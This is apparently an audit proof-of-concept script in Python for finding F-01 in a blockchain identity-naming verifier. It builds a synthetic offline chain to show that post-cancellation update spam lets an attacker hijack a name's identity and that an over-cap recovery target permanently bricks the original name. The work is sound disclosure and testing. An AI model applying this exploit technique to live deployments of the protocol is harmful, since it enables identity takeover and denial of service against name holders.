#!/usr/bin/env python3
"""PoC for F-01 [BLOCKER, Class I — H3-01 #1 & #3]:
0x0c Origin Recovery Automaton:
  (A) Post-cancel, pre-h_promo spam on B_1 retroactively erases a finalized pre-cap
      0x10 cancellation and hijacks the identity to B_2 (non-monotonic state machine,
      tools/seallink_verifier.py:7826-7841 & 7843-7859).
  (B) Over-cap non-truncated 0x0c target B_2 permanently bricks B_1 with
      ORIGIN_STATUS_INCOMPLETE instead of deterministic aborted_rec_invalid
      (tools/seallink_verifier.py:7205-7206).

Runs strictly offline on unmodified v1.0.0-draft.25 (93eb597) with strict Draft 2020-12
JSON Schema validation enabled (enforce_schemas=True, require_jsonschema=True).
"""
from __future__ import annotations

import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    op = {"kind": "key", "pk": pk33}
    spk = sl.compile_script_policy(op)[0].hex()
    return {"sk": sk, "pk33": pk33, "xonly": xonly, "owner_pol": op, "spk": spk}


def mk_sw_in(prev_txid: str, prev_vout: int, pk33: str, spk: str, extra_w=None) -> dict:
    w = extra_w if extra_w is not None else ["30440220" + "11" * 32 + "0220" + "22" * 32 + "01", pk33]
    return {
        "prev_txid": prev_txid,
        "prev_vout": prev_vout,
        "script_sig_hex": "",
        "sequence": 0xFFFFFFFF,
        "witness": w,
        "prevout_script_pubkey_hex": spk,
    }


def main() -> None:
    k_reg_own = mk_key("f01-reg-own")
    k_reg_cred = mk_key("f01-reg-cred")
    k_subj = mk_key("f01-subj")
    k_stat = mk_key("f01-stat")
    k_bind = mk_key("f01-bind")
    k_disp = mk_key("f01-disp")
    k_arb = mk_key("f01-arb")
    k_b1 = mk_key("f01-b1")
    k_b2 = mk_key("f01-b2")

    fund_tx = h32("f01-fund")
    reg_issuer_tx = h32("f01-reg-iss")
    stat_tx = h32("f01-stat-tx")
    bind_tx = h32("f01-bind-tx")
    rec_tx = h32("f01-rec-tx")
    orig_anc_tx = h32("f01-orig-anc")
    bind_0c_tx = h32("f01-bind-0c")
    b1_fu_tx = h32("f01-b1-fu")
    b2_fu_tx = h32("f01-b2-fu")
    rec_0c_tx = h32("f01-0c-tx")

    # Small max_history_steps=4 harness override models the 16,384 cap identically.
    v = sv.Tier1Verifier(
        max_history_steps=4,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        trusted_origin_issuer_pins=[
            {"name": "id/registrar", "registration": {"txid": reg_issuer_tx, "vout": 0}, "valid_from_height": 90}
        ],
    )
    assert v.enforce_schemas is True and v.require_jsonschema is True

    net = v.pinned_network
    genesis = v.pinned_genesis
    now = 1770000000

    rec_pol = {
        "kind": "branch",
        "template": "both_of_2",
        "keys": {"a": min(k_disp["pk33"], k_arb["pk33"]), "b": max(k_disp["pk33"], k_arb["pk33"])},
    }
    rec_spk, rec_ws = sl.compile_script_policy(rec_pol)
    rec_spk_hex = rec_spk.hex()

    blocks = {}
    btimes = {}
    for h in range(95, 410):
        blocks[h32(f"f01-b{h}")] = h
        btimes[str(h)] = now - (410 - h) * 600

    def bh(h: int) -> str:
        return h32(f"f01-b{h}")

    orig_p = {
        "type": "seallink-origin/1",
        "network": net,
        "genesis": genesis,
        "origin_class": "person",
        "issuer": {
            "name": "id/registrar",
            "registration": {"txid": reg_issuer_tx, "vout": 0},
            "owner_policy": k_reg_own["owner_pol"],
            "role_policy": {"m": 1, "pks": [k_reg_cred["xonly"]]},
        },
        "request_sha256": h32("f01-req"),
        "subject_initial_key": k_subj["xonly"],
        "binding_seal": {"txid": bind_tx, "vout": 0, "script_policy": k_bind["owner_pol"]},
        "status_seal": {"txid": stat_tx, "vout": 0, "script_policy": k_stat["owner_pol"]},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": k_b1["owner_pol"]},
        "name_recovery": {
            "mode": "dual_party_delayed",
            "delay_blocks": 144,
            "disposer_pk": k_disp["pk33"],
            "arbiter_pk": k_arb["pk33"],
            "recovery_seal": {"txid": rec_tx, "vout": 0, "script_policy": rec_pol},
        },
    }
    orig_env = sl.sign_envelope(orig_p, [k_reg_cred["sk"]])
    oid = sl.object_id(orig_p)

    b1_bind_p = {
        "type": "seallink-name-binding/1",
        "network": net,
        "genesis": genesis,
        "origin_id": oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/b1",
        "registration": {"txid": b1_fu_tx, "vout": 0},
        "owner_policy": k_b1["owner_pol"],
    }
    b1_bind_id = sl.object_id(b1_bind_p)

    b2_bind_p = {
        "type": "seallink-name-binding/1",
        "network": net,
        "genesis": genesis,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "recovery",
        "name": "id/b2",
        "registration": {"txid": b2_fu_tx, "vout": 0},
        "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": b1_bind_id,
        "next_recovery_vout": 1,
        "next_recovery_policy": rec_pol,
    }
    b2_bind_id = sl.object_id(b2_bind_p)

    op_09 = sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex()
    op_0c_init = sl.encode_opreturn(0x0C, b1_bind_id, reg_txid_hex=b1_fu_tx, reg_vout=0).hex()
    op_0c = sl.encode_opreturn(0x0C, b2_bind_id, reg_txid_hex=b2_fu_tx, reg_vout=0).hex()
    op_10 = sl.encode_opreturn(0x10, b2_bind_id).hex()

    sig_der = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"
    rec_in = mk_sw_in(rec_tx, 0, k_disp["pk33"], rec_spk_hex, extra_w=["", sig_der, sig_der, rec_ws.hex()])

    val_reg = sl.jcs_encode({"link": {"cred": k_reg_cred["xonly"]}})
    out_reg = sl.encode_name_output(
        "NAME_FIRSTUPDATE", bytes.fromhex(k_reg_own["spk"]), name=b"id/registrar", rand=b"\x01" * 20, value=val_reg
    ).hex()
    val_b1 = sl.jcs_encode({"link": {"origin": oid}})
    out_b1_fu = sl.encode_name_output(
        "NAME_FIRSTUPDATE", bytes.fromhex(k_b1["spk"]), name=b"id/b1", rand=b"\x02" * 20, value=val_b1
    ).hex()
    val_b2 = sl.jcs_encode({"link": {"origin": oid}})
    out_b2_fu = sl.encode_name_output(
        "NAME_FIRSTUPDATE", bytes.fromhex(k_b2["spk"]), name=b"id/b2", rand=b"\x03" * 20, value=val_b2
    ).hex()

    def build_chain(tip_h: int = 360, b1_extra=None, b2_extra_count: int = 0) -> sv.ChainView:
        b1_upds = [
            {
                "op": "NAME_FIRSTUPDATE",
                "txid": b1_fu_tx,
                "vout": 0,
                "confirmed_height": 102,
                "block_hash": bh(102),
                "output_script_hex": out_b1_fu,
                "owner_policy": k_b1["owner_pol"],
                "firstupdate_self_funded": True,
            }
        ]
        prev_b1 = b1_fu_tx
        for uh, opret in (b1_extra or []):
            tid = h32(f"f01-b1-u-{uh}-{len(b1_upds)}")
            out_u = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_b1["spk"]), name=b"id/b1", value=val_b1).hex()
            u = {
                "op": "NAME_UPDATE",
                "txid": tid,
                "vout": 0,
                "confirmed_height": uh,
                "block_hash": bh(uh),
                "output_script_hex": out_u,
                "owner_policy": k_b1["owner_pol"],
                "prev_input": {"txid": prev_b1, "vout": 0, "sighash_bytes": [1], "witness_policy": k_b1["owner_pol"]},
            }
            if opret:
                u["opreturn_hex"] = opret
            prev_b1 = tid
            b1_upds.append(u)

        b2_upds = [
            {
                "op": "NAME_FIRSTUPDATE",
                "txid": b2_fu_tx,
                "vout": 0,
                "confirmed_height": 150,
                "block_hash": bh(150),
                "output_script_hex": out_b2_fu,
                "owner_policy": k_b2["owner_pol"],
                "firstupdate_self_funded": True,
            }
        ]
        prev_b2 = b2_fu_tx
        for j in range(b2_extra_count):
            uh = 160 + j
            tid = h32(f"f01-b2-u-{j}")
            out_u = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_b2["spk"]), name=b"id/b2", value=val_b2).hex()
            b2_upds.append(
                {
                    "op": "NAME_UPDATE",
                    "txid": tid,
                    "vout": 0,
                    "confirmed_height": uh,
                    "block_hash": bh(uh),
                    "output_script_hex": out_u,
                    "owner_policy": k_b2["owner_pol"],
                    "prev_input": {"txid": prev_b2, "vout": 0, "sighash_bytes": [1], "witness_policy": k_b2["owner_pol"]},
                }
            )
            prev_b2 = tid

        txs = {
            fund_tx: {
                "txid": fund_tx,
                "confirmed_height": 95,
                "block_hash": bh(95),
                "inputs": [],
                "outputs": {
                    "0": {"script_pubkey_hex": k_stat["spk"], "value_sat": 10000},
                    "1": {"script_pubkey_hex": k_bind["spk"], "value_sat": 10000},
                    "2": {"script_pubkey_hex": k_disp["spk"], "value_sat": 10000},
                    "3": {"script_pubkey_hex": k_reg_own["spk"], "value_sat": 10000},
                },
            },
            stat_tx: {
                "txid": stat_tx,
                "confirmed_height": 100,
                "block_hash": bh(100),
                "inputs": [mk_sw_in(fund_tx, 0, k_stat["pk33"], k_stat["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_stat["spk"], "value_sat": 1000}},
            },
            bind_tx: {
                "txid": bind_tx,
                "confirmed_height": 100,
                "block_hash": bh(100),
                "inputs": [mk_sw_in(fund_tx, 1, k_bind["pk33"], k_bind["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_bind["spk"], "value_sat": 1000, "spent_by_txid": bind_0c_tx}},
            },
            rec_tx: {
                "txid": rec_tx,
                "confirmed_height": 100,
                "block_hash": bh(100),
                "inputs": [mk_sw_in(fund_tx, 2, k_disp["pk33"], k_disp["spk"])],
                "outputs": {"0": {"script_pubkey_hex": rec_spk_hex, "value_sat": 1000, "spent_by_txid": rec_0c_tx}},
            },
            orig_anc_tx: {
                "txid": orig_anc_tx,
                "confirmed_height": 101,
                "block_hash": bh(101),
                "inputs": [mk_sw_in(fund_tx, 3, k_reg_own["pk33"], k_reg_own["spk"])],
                "outputs": {"0": {"script_pubkey_hex": op_09, "value_sat": 0}},
                "opreturn_hex": op_09,
            },
            bind_0c_tx: {
                "txid": bind_0c_tx,
                "confirmed_height": 103,
                "block_hash": bh(103),
                "inputs": [mk_sw_in(bind_tx, 0, k_bind["pk33"], k_bind["spk"])],
                "outputs": {"0": {"script_pubkey_hex": op_0c_init, "value_sat": 0}},
                "opreturn_hex": op_0c_init,
            },
            rec_0c_tx: {
                "txid": rec_0c_tx,
                "confirmed_height": 200,
                "block_hash": bh(200),
                "inputs": [rec_in],
                "outputs": {
                    "0": {"script_pubkey_hex": op_0c, "value_sat": 0},
                    "1": {"script_pubkey_hex": rec_spk_hex, "value_sat": 1000},
                },
                "opreturn_hex": op_0c,
            },
        }
        return sv.ChainView(
            {
                "network": net,
                "genesis": genesis,
                "tip_height": tip_h,
                "tip_hash": bh(tip_h),
                "tip_header_time": now - 60,
                "tip_first_sight": now - 60,
                "tip_median_time_past": now - 120,
                "now": now,
                "clock_watermark": now,
                "in_ibd": False,
                "txindex": True,
                "node_reachable": True,
                "best_header_height": tip_h,
                "comparison_peers": [{"healthy": True, "height": tip_h, "hash_at_tip": bh(tip_h)}],
                "observation_bracket": {
                    "consistent": True,
                    "start": {"height": tip_h, "hash": bh(tip_h)},
                    "end": {"height": tip_h, "hash": bh(tip_h)},
                },
                "blocks": blocks,
                "block_times": btimes,
                "txs": txs,
                "names": {
                    "id/registrar": {
                        "name": "id/registrar",
                        "registration": {"txid": reg_issuer_tx, "vout": 0},
                        "registration_height": 96,
                        "updates": [
                            {
                                "op": "NAME_FIRSTUPDATE",
                                "txid": reg_issuer_tx,
                                "vout": 0,
                                "confirmed_height": 96,
                                "block_hash": bh(96),
                                "output_script_hex": out_reg,
                                "owner_policy": k_reg_own["owner_pol"],
                                "firstupdate_self_funded": True,
                            }
                        ],
                    },
                    "id/b1": {
                        "name": "id/b1",
                        "registration": {"txid": b1_fu_tx, "vout": 0},
                        "registration_height": 102,
                        "updates": b1_upds,
                    },
                    "id/b2": {
                        "name": "id/b2",
                        "registration": {"txid": b2_fu_tx, "vout": 0},
                        "registration_height": 150,
                        "updates": b2_upds,
                    },
                },
            }
        )

    ob = {
        "origin": orig_env,
        "origin_anchor_txid": orig_anc_tx,
        "name_binding": b1_bind_p,
        "name_binding_txid": bind_0c_tx,
        "recovery_bindings": [b2_bind_p],
    }

    # --- NEGATIVE CONTROL A: At tip=250 (after valid pre-cap 0x10 at h=210, update #2 <= cap 4),
    #     AND at tip=360 with 4 total updates (<= cap 4), B_1 stays alive (cancelled_restored)!
    st_neg_250, e_neg_250 = v.verify_origin_and_status(ob, build_chain(tip_h=250, b1_extra=[(210, op_10)]))
    assert e_neg_250 is None and st_neg_250 is not None
    assert st_neg_250["binding"]["name"] == "id/b1"
    assert [ev["outcome"] for ev in st_neg_250["recovery_events"]] == ["cancelled_restored"]

    st_neg_4, e_neg_4 = v.verify_origin_and_status(
        ob, build_chain(tip_h=360, b1_extra=[(210, op_10), (260, None), (270, None)])
    )
    assert e_neg_4 is None and st_neg_4 is not None
    assert st_neg_4["binding"]["name"] == "id/b1"
    assert [ev["outcome"] for ev in st_neg_4["recovery_events"]] == ["cancelled_restored"]

    # --- EXPLOIT A (Non-monotonic retroactive 0x10 erasure & hijack):
    #     Exact same finalized 0x10 at h=210, followed by 3 updates at h=260,270,280 (< h_promo=344).
    #     L7836 sees over-cap at win_end=343 and SKIPS scheduling h=210 -> retroactively promotes id/b2!
    st_hijack, e_hijack = v.verify_origin_and_status(
        ob, build_chain(tip_h=360, b1_extra=[(210, op_10), (260, None), (270, None), (280, None)])
    )
    assert e_hijack is None and st_hijack is not None
    assert st_hijack["binding"]["name"] == "id/b2", f"expected hijack to id/b2, got {st_hijack['binding']['name']}"
    assert [ev["outcome"] for ev in st_hijack["recovery_events"]] == ["promoted"]

    # --- NEGATIVE CONTROL B: Clean 0x0c target B_2 with 4 updates (<= cap 4) promotes cleanly.
    st_clean, e_clean = v.verify_origin_and_status(ob, build_chain(tip_h=360, b2_extra_count=3))
    assert e_clean is None and st_clean is not None and st_clean["binding"]["name"] == "id/b2"

    # --- EXPLOIT B (Over-cap non-truncated 0x0c target B_2 permanently bricks B_1):
    #     B_2 has 5 updates (> cap 4, history_truncated=False) by h_promo=344.
    #     SPEC-04 §6 mandates deterministic aborted_rec_invalid preserving B_1;
    #     code L7205 returns ORIGIN_STATUS_INCOMPLETE bricking B_1 permanently!
    st_brick, e_brick = v.verify_origin_and_status(ob, build_chain(tip_h=360, b2_extra_count=4))
    assert st_brick is None and e_brick == "ORIGIN_STATUS_INCOMPLETE", (st_brick, e_brick)

    print("PASS F-01: Confirmed BOTH exploits (A: retroactive 0x10 erasure hijacked id/b1 -> id/b2; B: over-cap B_2 bricked B_1 with ORIGIN_STATUS_INCOMPLETE) + negative controls.")


if __name__ == "__main__":
    main()
